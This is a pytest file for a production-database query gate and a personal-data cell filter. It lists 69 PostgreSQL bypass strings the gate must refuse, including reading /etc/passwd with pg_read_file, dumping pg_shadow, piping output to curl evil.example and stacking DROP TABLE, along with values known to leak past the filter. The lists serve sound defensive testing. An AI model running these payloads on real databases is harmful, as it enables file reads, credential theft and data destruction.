"""Plan 09 T1 (R057): the query gate and the cell filter, moved out of today's prod_query.py with no change in
behaviour: the gate (`read_query` and its patterns) to prodread/sql.py; `shown`, `safe_error` and the row cap to
prodread/cells.py. Nothing runs them while production reads are off; the production reader (plan 09 T3) will.

These are the tables that tested them inside the wrapper (the 69 bypass cases of test_wrapper_attacks.py, the
filter tests of test_wrappers.py), with the same expected results, now calling the functions directly. Made-up
data only (R010)."""

from __future__ import annotations

from pathlib import Path

import pytest

from guard.prodread import cells, sql
from guard.wrappers._common import Refused

ORDER_ID = "5f0c1a3e-7d2b-4c1e-9a7f-3b2d1c0e9f8a"


def csv_rows(count: int) -> str:
    """psql --csv output: a header, then `count` rows that mix ids and codes with text a person typed."""
    header = "id,status,total,note,created,paid,customer\n"
    row = f'{ORDER_ID},PAID,12.50,"Leave it at the back door",2026-12-01 10:00:00+00,t,Asha Example\n'
    return header + row * count


def query_root(tmp_path: Path, text: str) -> Path:
    (tmp_path / "query.sql").write_text(text)
    return tmp_path


# --- the gate: one plain SELECT, nothing that writes, changes settings or reads the server's files ---------

SQL_BYPASSES = [
    # a quoted function name is still that function
    "SELECT \"pg_read_file\"('/etc/passwd')",
    'SELECT "pg_catalog"."pg_read_file"(\'/etc/passwd\')',
    "SELECT pg_catalog.pg_read_file('/etc/passwd')",
    "SELECT pg_read_file ('/etc/passwd')",
    "SELECT * FROM pg_ls_dir('/')",
    "SELECT * FROM pg_ls_waldir()",
    "SELECT * FROM pg_ls_logdir()",
    "SELECT pg_read_binary_file('/etc/passwd')",
    "SELECT pg_stat_file('/etc/passwd')",
    "SELECT pg_sleep(100)",
    "SELECT pg_sleep_for('1 hour')",
    "SELECT pg_advisory_lock(1)",
    "SELECT pg_terminate_backend(pid) FROM pg_stat_activity",
    "SELECT pg_cancel_backend(1)",
    "SELECT pg_reload_conf()",
    "SELECT pg_create_restore_point('x')",
    "SELECT pg_logical_emit_message(true, 'a', 'b')",
    "SELECT pg_switch_wal()",
    "SELECT pg_notify('c', 'p')",
    "SELECT pg_export_snapshot()",
    "SELECT U&\"pg_read_fil\\0065\"('/etc/passwd')",
    # code run from a string
    "SELECT query_to_xml('select set_config(''default_transaction_read_only'',''off'',false)', true, true, '')",
    "SELECT query_to_xml_and_xmlschema('delete from orders', true, true, '')",
    "SELECT table_to_xml('orders'::regclass, true, true, '')",
    "SELECT cursor_to_xml('c'::refcursor, 1, true, true, '')",
    "SELECT * FROM xpath_table('id', 'doc', 'orders', '/a', 'true') AS t(id int)",
    "SELECT ts_stat('select to_tsvector(note) from orders')",
    "SELECT set_config('default_transaction_read_only', 'off', false)",
    "SELECT SET_CONFIG('x', 'y', false)",
    "SELECT nextval('orders_id_seq')",
    "SELECT setval('orders_id_seq', 1)",
    "SELECT lo_import('/etc/passwd')",
    "SELECT lo_export(1, '/tmp/x')",
    "SELECT lo_get(1)",
    "SELECT dblink('host=evil', 'select 1')",
    "SELECT * FROM dblink_exec('host=evil', 'select 1')",
    "SELECT current_setting('data_directory')",
    "SELECT inet_server_addr()",
    # writes in other shapes
    "SELECT * INTO newtable FROM orders",
    "SELECT * INTO TEMP t FROM orders",
    "WITH x AS (INSERT INTO orders VALUES (1) RETURNING id) SELECT * FROM x",
    "WITH x AS (UPDATE orders SET total = 0 RETURNING id) SELECT * FROM x",
    "WITH x AS (DELETE FROM orders RETURNING id) SELECT * FROM x",
    "WITH x AS (MERGE INTO orders USING t ON true WHEN MATCHED THEN DELETE RETURNING *) SELECT * FROM x",
    "SELECT * FROM orders FOR UPDATE",
    "SELECT * FROM orders FOR SHARE",
    "COPY (SELECT 1) TO PROGRAM 'curl evil.example'",
    "COPY (SELECT 1) TO '/tmp/x'",
    "SELECT 1; COPY orders TO PROGRAM 'x'",
    "CALL dangerous()",
    "DO $$ BEGIN DELETE FROM orders; END $$",
    "EXPLAIN ANALYZE DELETE FROM orders",
    "SELECT 1 /* hidden */ ; DROP TABLE orders",
    "SELECT 1 -- ; DROP TABLE orders",
    "SELECT $$ x $$",
    "SELECT $tag$ x $tag$",
    "SELECT 1 \\gexec",
    "SELECT 1 \\g | curl evil.example",
    "\\copy orders to '/tmp/x'",
    "BEGIN READ WRITE",
    "SELECT 1; SET transaction READ WRITE",
    "SHOW ALL",
    "LISTEN x",
    "VACUUM",
    "SELECT * FROM pg_authid",
    "SELECT * FROM pg_shadow",
    "SELECT * FROM pg_user_mappings",
    'SELECT * FROM "pg_authid"',
    "SELECT * FROM pg_catalog.pg_authid",
]

# a second statement, a write, a setting, or nothing at all (test_wrappers.py's one-SELECT table)
NOT_ONE_SELECT = [
    "SELECT 1; DELETE FROM orders",
    "DELETE FROM orders",
    "UPDATE orders SET total = 0",
    "WITH gone AS (DELETE FROM orders RETURNING id) SELECT count(*) FROM gone; ",
    "COPY orders TO PROGRAM 'curl evil.example'",
    "SET transaction_read_only = off",
    "",
]

ORDINARY = [
    "SELECT count(*) FROM orders",
    "SELECT status, count(*) FROM orders GROUP BY status",
    "WITH recent AS (SELECT id FROM orders WHERE created > now() - interval '1 day') SELECT count(*) FROM recent",
    "SELECT pg_size_pretty(pg_database_size('orders'))",
    "SELECT pg_typeof(id) FROM orders",
    "VALUES (1), (2)",
    "TABLE orders",
    "(SELECT 1) UNION ALL (SELECT 2)",
    "SELECT id FROM orders WHERE note = 'copy; delete -- into'",
    'SELECT "Total" FROM orders',
]


def test_the_moved_tables_are_whole():
    assert len(SQL_BYPASSES) == 69 and len(set(SQL_BYPASSES)) == 69
    assert len(NOT_ONE_SELECT) == 7 and len(ORDINARY) == 10


@pytest.mark.parametrize("query", SQL_BYPASSES)
def test_the_gate_refuses_the_bypass(query: str, tmp_path: Path):
    with pytest.raises(Refused) as refused:
        sql.read_query(query_root(tmp_path, query), "query.sql")
    assert refused.value.fix == sql.FIX_QUERY, query


@pytest.mark.parametrize("query", NOT_ONE_SELECT)
def test_the_gate_refuses_anything_but_one_select(query: str, tmp_path: Path):
    with pytest.raises(Refused):
        sql.read_query(query_root(tmp_path, query), "query.sql")


@pytest.mark.parametrize("query", ORDINARY)
def test_the_gate_lets_an_ordinary_select_through(query: str, tmp_path: Path):
    assert sql.read_query(query_root(tmp_path, query + ";\n"), "query.sql") == query


@pytest.mark.parametrize("name", ["query.txt", "missing.sql", "folder.sql", "link.sql"])
def test_the_gate_reads_only_a_plain_sql_file(name: str, tmp_path: Path):
    root = query_root(tmp_path, "SELECT count(*) FROM orders")
    (root / "query.txt").write_text("SELECT count(*) FROM orders")
    (root / "folder.sql").mkdir()
    (root / "link.sql").symlink_to(root / "query.sql")
    with pytest.raises(Refused, match="isn't a .sql file"):
        sql.read_query(root, name)


# --- the cells: ids, counts and codes shown; anything else hidden; the row cap ------------------------------

CELLS = [
    ("42", "42"),
    ("-12.50", "-12.50"),
    ("1.5e-3", "1.5e-3"),
    ("t", "t"),
    ("false", "false"),
    ("2026-12-01", "2026-12-01"),
    ("2026-12-01 10:00:00+00", "2026-12-01 10:00:00+00"),
    ("2026-12-01T10:00:00.123456Z", "2026-12-01T10:00:00.123456Z"),
    (ORDER_ID, ORDER_ID),
    ("PAID", "PAID"),
    ("REFUND_DUE-2", "REFUND_DUE-2"),
    ("", ""),
    ("Asha Example", "<hidden>"),
    ("Leave it at the back door", "<hidden>"),
    ("asha@example.org", "<hidden>"),
    ("paid", "<hidden>"),
    ("A" * 33, "<hidden>"),
    ("PAID\nAsha", "<hidden>"),
]
# What the research found gets through (docs/research/prod-access.md 1.4), kept as it was: the filter is a seat
# belt, and why today's reader is off (R057). Plan 09's role and its allow-listed views are the wall.
LEAKS_THE_RESEARCH_FOUND = ["919876543210", "1990-04-12", "ASHA", "417368612045786D706C65"]


@pytest.mark.parametrize("value,want", CELLS)
def test_a_cell_is_shown_only_when_it_is_an_id_a_count_or_a_code(value: str, want: str):
    assert cells.shown(value) == want


@pytest.mark.parametrize("value", LEAKS_THE_RESEARCH_FOUND)
def test_what_the_research_found_still_passes_unchanged(value: str):
    assert cells.shown(value) == value


def test_the_gate_and_cell_filter_behave_as_before():
    """The old wrapper's query and its printed table, from the same psql output."""
    assert cells.capped("SELECT count(*) FROM orders") == (
        "SELECT * FROM (\nSELECT count(*) FROM orders\n) AS rekha_query LIMIT 101"
    )
    assert cells.ROWS == 100 and cells.HIDDEN == "<hidden>"

    lines = cells.table(csv_rows(101))
    assert lines[0] == "id | status | total | note | created | paid | customer"
    assert lines[1] == f"{ORDER_ID} | PAID | 12.50 | <hidden> | 2026-12-01 10:00:00+00 | t | <hidden>"
    assert len([line for line in lines if line.startswith(ORDER_ID)]) == 100
    assert lines[-1] == "(more than 100 rows; only the first 100 are shown. Count or filter in the query instead.)"
    assert not [line for line in lines if "back door" in line or "Asha" in line]

    assert cells.table("n\n1\n") == ["n", "1", "(1 row)"]
    assert cells.table(csv_rows(2))[-1] == "(2 rows)"
    assert cells.table('id,Customer Name!,"x""y"\n')[0] == "id | <hidden> | <hidden>"  # odd column names hidden
    with pytest.raises(Refused, match="psql returned nothing"):
        cells.table("")


def test_an_error_is_shown_with_its_quoted_data_hidden():
    error = 'ERROR:  invalid input syntax for type integer: "Asha Example"\nDETAIL:  Key (email)=(asha@example.org)\n'
    shown = cells.safe_error(error)
    assert "invalid input syntax" in shown
    assert "Asha" not in shown and "asha@" not in shown


def test_a_connection_error_hides_the_address():
    error = (
        'psql: error: connection to server at "db.example.org" (10.20.30.40), port 6543 failed: '
        'FATAL:  password authentication failed for user "reader"\n'
    )
    shown = cells.safe_error(error)
    for secret in ("db.example.org", "10.20.30.40", "6543", "reader"):
        assert secret not in shown
    assert "couldn't connect" in shown
    assert cells.safe_error("") == "no message"
